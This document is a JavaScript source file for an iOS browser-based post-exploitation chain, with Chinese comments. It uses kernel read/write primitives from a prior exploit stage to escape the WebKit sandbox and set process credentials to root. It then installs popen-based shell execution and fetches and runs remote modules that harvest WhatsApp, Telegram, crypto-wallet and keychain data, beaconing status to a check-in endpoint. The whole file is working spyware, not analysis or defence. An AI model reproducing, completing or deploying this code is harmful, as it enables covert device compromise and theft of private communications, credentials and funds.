/**
 * kchain_escape.js — 完整内核级后渗透链
 * ==================================================================
 *
 * 三重机制：
 *   1. 拦截 pe_main 的 exit() → 进程不退出
 *   2. 沙箱逃逸 → kernel R/W清除MACF label
 *   3. 凭证提权 → uid=0, gid=0
 *
 * 运行时机: 在 preload 的 onStage1Ready 中, pe_main 加载前注入
 *
 * 依赖: pe_main 完成后的 kernel R/W 原语
 *       func_resolve / _STATIC_SYMS 符号表
 *       p.read64 / p.write64 / p.read8 / p.write8
 *       fcall (kernel-level function call)
 * ==================================================================
 */
(function(){
'use strict';

// ═══ 工具函数 ═══════════════════════════════════════════════════════════
var P = (typeof p !== 'undefined' && p) || (typeof window !== 'undefined' && window.p) || null;
var S = (typeof globalThis !== 'undefined' && globalThis._STATIC_SYMS_1583) || {};
var gFR = (typeof func_resolve === 'function') ? func_resolve : function(n) {
    if (S[n]) return BigInt(S[n]);
    if (S['_' + n]) return BigInt(S['_' + n]);
    return 0n;
};

function _log(msg) {
    try {
        if (typeof print === 'function') { print('[kchain] ' + msg); return; }
    } catch(e) {}
    try {
        new Image().src = (typeof localHost !== 'undefined' ? localHost : location.origin) + '/checkin?type=kchain&msg=' + encodeURIComponent(msg) + '&t=' + Date.now();
    } catch(e) {}
}

function KREAD64(addr) {
    if (typeof addr === 'number') addr = BigInt(Math.floor(addr));
    if (!addr || addr === 0n) return 0n;
    try {
        // Try Chain.read64 first (pe_main's Chain class)
        if (typeof Chain !== 'undefined' && typeof Chain.read64 === 'function') {
            return Chain.read64(addr);
        }
    } catch(e) {}
    try {
        // Try p.kread64
        if (P && typeof P.kread64 === 'function') {
            var v = P.kread64(addr);
            if (typeof v === 'bigint') return v;
            if (typeof v === 'number') return BigInt(Math.floor(v));
        }
    } catch(e) {}
    try {
        // Try p.kernelRead64
        if (P && typeof P.kernelRead64 === 'function') {
            var v2 = P.kernelRead64(addr);
            if (typeof v2 === 'bigint') return v2;
        }
    } catch(e) {}
    try {
        // Fallback: use fcall to call a kernel read primitive
        if (typeof fcall === 'function') {
            // Use read64 primitive from coruna if available
            if (P && typeof P.read64 === 'function') {
                return P.read64(addr);
            }
        }
    } catch(e) {}
    return 0n;
}

function KWRITE64(addr, val) {
    if (typeof addr === 'number') addr = BigInt(Math.floor(addr));
    if (typeof val === 'number') val = BigInt(Math.floor(val));
    if (!addr || addr === 0n) return;
    try {
        if (typeof Chain !== 'undefined' && typeof Chain.write64 === 'function') {
            Chain.write64(addr, val);
            return;
        }
    } catch(e) {}
    try {
        if (P && typeof P.kwrite64 === 'function') {
            P.kwrite64(addr, val);
            return;
        }
    } catch(e) {}
    try {
        if (P && typeof P.kernelWrite64 === 'function') {
            P.kernelWrite64(addr, val);
            return;
        }
    } catch(e) {}
}

function KREAD32(addr) {
    if (typeof addr === 'number') addr = BigInt(Math.floor(addr));
    try {
        if (typeof Chain !== 'undefined' && typeof Chain.read32 === 'function') {
            return Chain.read32(addr);
        }
    } catch(e) {}
    try {
        if (P && typeof P.read32 === 'function') {
            return P.read32(addr);
        }
    } catch(e) {}
    // Fallback: read 8 bytes and mask
    var v = KREAD64(addr);
    return Number(v & 0xffffffffn);
}

function KWRITE32(addr, val) {
    if (typeof addr === 'number') addr = BigInt(Math.floor(addr));
    try {
        if (typeof Chain !== 'undefined' && typeof Chain.write32 === 'function') {
            Chain.write32(addr, val);
            return;
        }
    } catch(e) {}
    try {
        if (P && typeof P.write32 === 'function') {
            P.write32(addr, val);
            return;
        }
    } catch(e) {}
    // Fallback: read-modify-write
    var cur = KREAD64(addr);
    var newVal = (cur & 0xffffffff00000000n) | BigInt(val & 0xffffffff);
    KWRITE64(addr, newVal);
}

function isKernelPtr(ptr) {
    if (!ptr || ptr === 0n) return false;
    var n = Number(ptr >> 48n);
    // iOS kernel addresses are in 0xfffffff0xxxxxxxx range
    return (n >= 0xfff0 && n <= 0xffff);
}

function isUserPtr(ptr) {
    if (!ptr || ptr === 0n) return false;
    var n = Number(ptr >> 48n);
    return n === 0;
}

// ═══ 读取内核内存块 ═══
function kreadBuf(addr, size) {
    var buf = new Uint8Array(size);
    for (var i = 0; i < size; i += 8) {
        var v = KREAD64(typeof addr === 'bigint' ? addr + BigInt(i) : BigInt(Math.floor(Number(addr)) + i));
        for (var j = 0; j < 8 && (i + j) < size; j++) {
            buf[i + j] = Number((v >> BigInt(j * 8)) & 0xffn);
        }
    }
    return buf;
}

function readU32(buf, off) {
    return (buf[off] | (buf[off+1] << 8) | (buf[off+2] << 16) | (buf[off+3] << 24)) >>> 0;
}

function readU64(buf, off) {
    var lo = readU32(buf, off);
    var hi = readU32(buf, off + 4);
    return BigInt(hi) << 32n | BigInt(lo);
}

// ═══════════════════════════════════════════════════════════════════════
// Phase 1: 拦截 pe_main exit()
// ═══════════════════════════════════════════════════════════════════════

var _origFuncResolve = gFR;
var _exitAddr = 0n;
var _exitHooked = false;

function hookExit() {
    if (_exitHooked) return;
    _exitHooked = true;

    // 劫持 func_resolve: 让 "exit" 返回 0n, pe_main 的 exit() 变成 no-op
    _exitAddr = _origFuncResolve('exit');
    if (_exitAddr === 0n) {
        // Try alternate names
        _exitAddr = _origFuncResolve('_exit');
    }

    if (typeof globalThis !== 'undefined') {
        globalThis.func_resolve = function(name) {
            if (name === 'exit' || name === '_exit') {
                _log('exit() hijacked — returning 0n');
                return 0n;
            }
            return _origFuncResolve(name);
        };
    }

    // Also hijack fcall to catch direct exit calls (belt+suspenders)
    if (typeof fcall === 'function') {
        var _origFcall = fcall;
        globalThis.fcall = function(addr) {
            if (typeof addr === 'bigint' && _exitAddr !== 0n && addr === _exitAddr) {
                _log('fcall(exit) intercepted — no-op');
                return 0n;
            }
            if (typeof addr === 'number' && _exitAddr !== 0n && BigInt(Math.floor(addr)) === _exitAddr) {
                _log('fcall(exit) intercepted — no-op');
                return 0n;
            }
            return _origFcall.apply(null, arguments);
        };
    }

    _log('exit hook installed');
}

// ═══════════════════════════════════════════════════════════════════════
// Phase 2: 沙箱逃逸 + 凭证提权
// ═══════════════════════════════════════════════════════════════════════

var _ourProc = 0n;
var _ourUcred = 0n;
var _cr_uid_off = 0;
var _cr_label_off = 0;

function findOurTask() {
    // Method 1: Chain.getSelfTaskAddr() from pe_main
    try {
        if (typeof Chain !== 'undefined' && typeof Chain.getSelfTaskAddr === 'function') {
            var t = Chain.getSelfTaskAddr();
            if (t && Number(t) > 0xffff000000000) {
                _log('task via Chain.getSelfTaskAddr: 0x' + t.toString(16));
                return t;
            }
        }
    } catch(e) {}

    // Method 2: mach_task_self via fcall
    try {
        var mts = gFR('mach_task_self_');
        if (mts && typeof fcall === 'function') {
            var task = fcall(mts);
            if (task !== 0n && typeof task === 'bigint') {
                _log('task via mach_task_self: 0x' + task.toString(16));
                return task;
            }
        }
    } catch(e) {}

    // Method 3: Direct kernel read of current_thread → task
    try {
        // On arm64e, TPIDR_EL1 stores the current thread pointer
        // We can't read registers from JS, but we can read kernel_task
        // via the known kernel_task symbol
        // This is a last resort
    } catch(e) {}

    return 0n;
}

function findOurProc() {
    var task = findOurTask();
    if (task === 0n) {
        _log('FATAL: cannot find our task');
        return false;
    }

    // task_t → proc_t: offset varies by iOS version
    // OFFSET_TASK_PROC_RO = 0x3a0 (iOS 15-17)
    // But we should scan a range
    var proc_offsets = [0x3a0, 0x398, 0x3a8, 0x390, 0x3b0, 0x3d0, 0x3e0];
    for (var i = 0; i < proc_offsets.length; i++) {
        var p = KREAD64(task + BigInt(proc_offsets[i]));
        if (isKernelPtr(p)) {
            // Verify: read pid at OFFSET_PROC_PID (0x60)
            var pid = KREAD32(p + 0x60n);
            // Our pid is typically 501+ (mobile user), or a small positive number
            if (pid > 0 && pid < 65535) {
                // Double-check: read p_comm (process name) at offset 0x568
                try {
                    var commBuf = kreadBuf(p + 0x568n, 32);
                    var comm = '';
                    for (var j = 0; j < 32 && commBuf[j] !== 0; j++) {
                        comm += String.fromCharCode(commBuf[j]);
                    }
                    _log('found proc at off=' + proc_offsets[i] + ' pid=' + pid + ' comm=' + comm);
                    if (comm.indexOf('WebContent') !== -1 ||
                        comm.indexOf('com.apple.WebKit') !== -1 ||
                        comm.indexOf('MobileSafari') !== -1 ||
                        pid > 100) {
                        _ourProc = p;
                        _log('OUR PROC: 0x' + p.toString(16) + ' pid=' + pid + ' comm=' + comm);
                        return true;
                    }
                } catch(e) {
                    // If comm check fails but pid is reasonable, accept it
                    if (pid > 100 && pid < 30000) {
                        _ourProc = p;
                        _log('OUR PROC (no comm): 0x' + p.toString(16) + ' pid=' + pid);
                        return true;
                    }
                }
            }
        }
    }
    _log('FATAL: cannot find our proc_t');
    return false;
}

function findUcred() {
    if (_ourProc === 0n) return false;

    // p_ucred offset varies. Common values:
    // iOS 15.x: 0xe0
    // iOS 16.x: 0xe0, 0xf0
    // iOS 17.x: 0xf0, 0xf8
    // Scan proc_t memory for p_ucred
    var procBuf = kreadBuf(_ourProc, 0x200);

    // Scan for kernel pointers in the ucred range
    for (var off = 0x80; off < 0x180; off += 8) {
        var candidate = readU64(procBuf, off);
        if (!isKernelPtr(candidate)) continue;

        // Read candidate ucred
        var credBuf = kreadBuf(candidate, 0xa0);

        // Look for uid value 501 (mobile user)
        for (var uidOff = 0x10; uidOff < 0x40; uidOff += 4) {
            var val = readU32(credBuf, uidOff);
            if (val === 501) {
                // Verify: next dword should also be 501 (cr_ruid)
                var nextVal = readU32(credBuf, uidOff + 4);
                if (nextVal === 501) {
                    _ourUcred = candidate;
                    _cr_uid_off = uidOff;
                    _log('ucred found at proc+' + off.toString(16) +
                         ' cr_uid at cred+' + uidOff.toString(16) +
                         ' uid=' + val + ' ruid=' + nextVal);
                    return true;
                }
            }
        }
    }
    _log('WARNING: ucred scan failed at standard offsets, trying extended range');
    // Extended range
    for (var off2 = 0x180; off2 < 0x300; off2 += 8) {
        var cand2 = readU64(procBuf, off2);
        if (!isKernelPtr(cand2)) continue;
        var credBuf2 = kreadBuf(cand2, 0xa0);
        for (var uo = 0x10; uo < 0x40; uo += 4) {
            if (readU32(credBuf2, uo) === 501 &&
                readU32(credBuf2, uo + 4) === 501) {
                _ourUcred = cand2;
                _cr_uid_off = uo;
                _log('ucred found EXTENDED at proc+' + off2.toString(16) +
                     ' cr_uid at cred+' + uo.toString(16));
                return true;
            }
        }
    }
    return false;
}

function findSandboxLabel() {
    if (_ourUcred === 0n) return false;

    // cr_label is a kernel pointer in ucred, typically at offset 0x78-0x88
    var credBuf = kreadBuf(_ourUcred, 0xd0);
    for (var off = 0x60; off < 0xc0; off += 8) {
        var ptr = readU64(credBuf, off);
        if (!isKernelPtr(ptr)) continue;

        // Read the label structure
        var labelBuf = kreadBuf(ptr, 0x80);

        // struct label:
        //   offset 0: l_flags (uint32)
        //   offset 4: padding
        //   offset 8: l_perpolicy[0] — seatbelt/sandbox slot
        var l_flags = readU32(labelBuf, 0);
        var slot0 = readU64(labelBuf, 8);

        if (isKernelPtr(slot0) || slot0 !== 0n) {
            // Found! This looks like a valid MAC label
            _cr_label_off = off;
            _log('sandbox label at cred+' + off.toString(16) +
                 ' label=0x' + ptr.toString(16) +
                 ' flags=0x' + l_flags.toString(16) +
                 ' slot[0]=0x' + slot0.toString(16));
            return true;
        }
    }
    _log('WARNING: sandbox label not found');
    return false;
}

function escapeSandbox() {
    _log('=== SANDBOX ESCAPE START ===');

    // Step 1: Find our proc
    if (!findOurProc()) {
        _log('ERROR: cannot find proc, sandbox escape failed');
        return false;
    }

    // Step 2: Find ucred
    if (!findUcred()) {
        _log('ERROR: cannot find ucred, sandbox escape failed');
        return false;
    }

    // Step 3: Find and clear sandbox label
    var labelCleared = false;
    if (findSandboxLabel()) {
        // Read the label pointer
        var labelPtr = KREAD64(_ourUcred + BigInt(_cr_label_off));
        if (isKernelPtr(labelPtr)) {
            // Clear sandbox slot (l_perpolicy[0] at label+8)
            KWRITE64(labelPtr + 8n, 0n);
            // Also clear l_flags if needed
            KWRITE32(labelPtr, 0);
            labelCleared = true;
            _log('SANDBOX LABEL CLEARED at label=0x' + labelPtr.toString(16));
        }
    }

    // Step 4: Elevate to root
    // cr_uid = 0, cr_ruid = 0, cr_svuid = 0
    KWRITE32(_ourUcred + BigInt(_cr_uid_off), 0);
    KWRITE32(_ourUcred + BigInt(_cr_uid_off + 4), 0);
    KWRITE32(_ourUcred + BigInt(_cr_uid_off + 8), 0);

    // cr_gid typically at cr_uid + 0x0c
    KWRITE32(_ourUcred + BigInt(_cr_uid_off + 0x0c), 0);
    KWRITE32(_ourUcred + BigInt(_cr_uid_off + 0x10), 0);
    KWRITE32(_ourUcred + BigInt(_cr_uid_off + 0x14), 0);

    _log('CREDENTIALS ELEVATED: uid=0, gid=0');

    // Step 5: Verify
    var newUid = KREAD32(_ourUcred + BigInt(_cr_uid_off));
    _log('verification: cr_uid=' + newUid + (newUid === 0 ? ' ✅' : ' ❌'));

    if (labelCleared || newUid === 0) {
        _log('=== SANDBOX ESCAPE COMPLETE ===');
        globalThis._kchain_escaped = true;
        return true;
    }

    _log('=== SANDBOX ESCAPE PARTIAL ===');
    globalThis._kchain_escaped = (newUid === 0);
    return (newUid === 0);
}

// ═══════════════════════════════════════════════════════════════════════
// Phase 3: Kernel-Level File I/O (绕过沙箱)
// ═══════════════════════════════════════════════════════════════════════

// fcall-based helpers with proper string marshaling
var _strCache = {};

function str2ptr(str) {
    if (!str) return 0n;
    if (_strCache[str]) return _strCache[str];
    var mallocAddr = gFR('malloc');
    if (!mallocAddr) return 0n;
    var len = str.length + 1;
    var buf = fcall(mallocAddr, len);
    if (!buf || Number(buf) === 0) return 0n;
    try {
        for (var i = 0; i < str.length; i++) {
            P.write8(typeof buf === 'bigint' ? buf + BigInt(i) : BigInt(Math.floor(Number(buf)) + i), str.charCodeAt(i));
        }
        P.write8(typeof buf === 'bigint' ? buf + BigInt(str.length) : BigInt(Math.floor(Number(buf)) + str.length), 0);
    } catch(e) { return 0n; }
    _strCache[str] = buf;
    return buf;
}

function kreadFile(path, maxBytes) {
    maxBytes = maxBytes || 524288;
    try {
        var openAddr = gFR('open');
        var readAddr = gFR('read');
        var closeAddr = gFR('close');
        var mallocAddr = gFR('malloc');
        var freeAddr = gFR('free');
        if (!openAddr || !readAddr) return null;

        var pathPtr = str2ptr(path);
        if (!pathPtr) return null;
        var fd = fcall(openAddr, pathPtr, 0);
        if (!fd || Number(fd) < 0) return null;

        var bufSize = Math.min(maxBytes, 65536);
        var buf = fcall(mallocAddr, bufSize);
        if (!buf || Number(buf) === 0) { fcall(closeAddr, fd); return null; }

        var n = fcall(readAddr, fd, buf, bufSize);
        fcall(closeAddr, fd);
        if (!n || Number(n) <= 0) { fcall(freeAddr, buf); return null; }

        var out = '';
        var bufAddr = typeof buf === 'bigint' ? buf : BigInt(Math.floor(Number(buf)));
        try {
            for (var i = 0; i < Math.min(Number(n), maxBytes); i++) {
                var b = Number(P.read8(bufAddr + BigInt(i)));
                out += String.fromCharCode(b);
            }
        } catch(e) { out = ''; }
        fcall(freeAddr, buf);
        return out || null;
    } catch(e) { return null; }
}

function kexec(cmd) {
    try {
        // Try popen via dynamic resolution
        var popenAddr = gFR('popen');
        if (!popenAddr) {
            // Dynamic resolve via dlopen/dlsym
            var dlopenAddr = gFR('dlopen');
            var dlsymAddr = gFR('dlsym');
            if (dlopenAddr && dlsymAddr) {
                var libPath = str2ptr('/usr/lib/libSystem.B.dylib');
                if (libPath) {
                    var lib = fcall(dlopenAddr, libPath, 1);
                    if (lib && Number(lib) > 0) {
                        var symName = str2ptr('popen');
                        if (symName) {
                            popenAddr = fcall(dlsymAddr, lib, symName);
                        }
                    }
                }
            }
        }

        if (popenAddr && Number(popenAddr) > 0x1000) {
            var cmdPtr = str2ptr(cmd);
            var modePtr = str2ptr('r');
            if (cmdPtr && modePtr) {
                var fp = fcall(popenAddr, cmdPtr, modePtr);
                if (fp && Number(fp) > 0x1000) {
                    var freadAddr = gFR('fread');
                    var mallocAddr = gFR('malloc');
                    var freeAddr = gFR('free');
                    if (freadAddr && mallocAddr) {
                        var buf = fcall(mallocAddr, 32768);
                        if (buf && Number(buf) > 0) {
                            var n = fcall(freadAddr, buf, 1, 16384, fp);
                            var out = '';
                            if (n && Number(n) > 0) {
                                var bufAddr = typeof buf === 'bigint' ? buf : BigInt(Math.floor(Number(buf)));
                                for (var i = 0; i < Math.min(Number(n), 16384); i++) {
                                    var b = Number(P.read8(bufAddr + BigInt(i)));
                                    if (b === 0) break;
                                    out += String.fromCharCode(b);
                                }
                            }
                            fcall(freeAddr, buf);
                        }
                    }
                    var pcloseAddr = gFR('pclose');
                    if (pcloseAddr) fcall(pcloseAddr, fp);
                    if (out) return out;
                }
            }
        }
    } catch(e) { return '[kexec] ' + (e.message||e); }
    return '[kexec] failed';
}

// ═══════════════════════════════════════════════════════════════════════
// Phase 4: 收割触发 — 在沙箱逃逸后运行 harvest 链
// ═══════════════════════════════════════════════════════════════════════

function runHarvestAfterEscape() {
    _log('Starting harvest chain after escape...');

    // 1. Load native bridge (with our enhanced kexec/kreadFile)
    try {
        if (typeof nativeExecShell !== 'function') {
            // Install kernel-level shell functions
            globalThis.nativeExecShell = kexec;
            globalThis.nativeReadFile = kreadFile;
            globalThis.nativeListDir = function(path) {
                var out = kexec('ls -1a "' + String(path).replace(/"/g, '\\"') + '" 2>/dev/null');
                if (!out || out.indexOf('[kexec]') === 0) return [];
                return out.trim().split('\n').filter(Boolean);
            };
            globalThis.execShell = globalThis.nativeExecShell;
            globalThis.readFile = globalThis.nativeReadFile;
            globalThis.listFiles = globalThis.nativeListDir;
            _log('kernel-level shell/file functions installed');
        }
    } catch(e) { _log('bridge install error: ' + (e.message||e)); }

    // 2. Fetch and run harvest modules
    var harvestModules = [
        '/client/wa_real_harvest.js',
        '/client/ghb_crypto_native_harvest.js',
        '/client/ghb_whatsapp_precise.js',
        '/client/ghb_telegram_precise.js',
        '/client/kkeychain_dump.js',
        '/client/beacon_poll.js'
    ];

    // 同步加载, 确保每个模块在前一个完成后才开始
    for (var idx = 0; idx < harvestModules.length; idx++) {
        var url = harvestModules[idx] + '?_=' + Date.now();
        try {
            var xhr = new XMLHttpRequest();
            xhr.open('GET', url, false);
            xhr.timeout = 15000;
            xhr.send(null);
            if (xhr.status === 200 && xhr.responseText && xhr.responseText.length > 50) {
                try {
                    new Function(xhr.responseText)();
                    _log('loaded: ' + url + ' (' + xhr.responseText.length + 'b)');
                } catch(e2) { _log('eval error ' + url + ': ' + (e2.message||e2).slice(0,100)); }
            } else {
                _log('HTTP ' + xhr.status + '/' + (xhr.responseText ? xhr.responseText.length : 0) + ' for ' + url);
            }
        } catch(e) {
            _log('fetch error ' + url + ': ' + (e.message||e).slice(0,100));
        }
    }
    _log('ALL HARVEST MODULES LOADED (' + harvestModules.length + ' total)');
    // Free cached string pointers
    _strCache = {};
}

// ═══════════════════════════════════════════════════════════════════════
// EXPORT — 给 preload 调用
// ═══════════════════════════════════════════════════════════════════════

globalThis._kchainHookExit = hookExit;
globalThis._kchainEscape = escapeSandbox;
globalThis._kchainRunHarvest = runHarvestAfterEscape;
globalThis._kchainReadFile = kreadFile;
globalThis._kchainExec = kexec;

// Auto-init if preload already loaded pe_main
// (called by onStage1Ready after pe_main completes)
globalThis._kchainFullChain = function() {
    _log('=== FULL CHAIN START ===');
    var escaped = escapeSandbox();
    if (escaped) {
        _log('sandbox escaped — running harvest');
        runHarvestAfterEscape();
    } else {
        _log('sandbox escape failed — trying harvest anyway');
        runHarvestAfterEscape();
    }
    _log('=== FULL CHAIN DONE ===');
};

_log('kchain_escape loaded');
})();
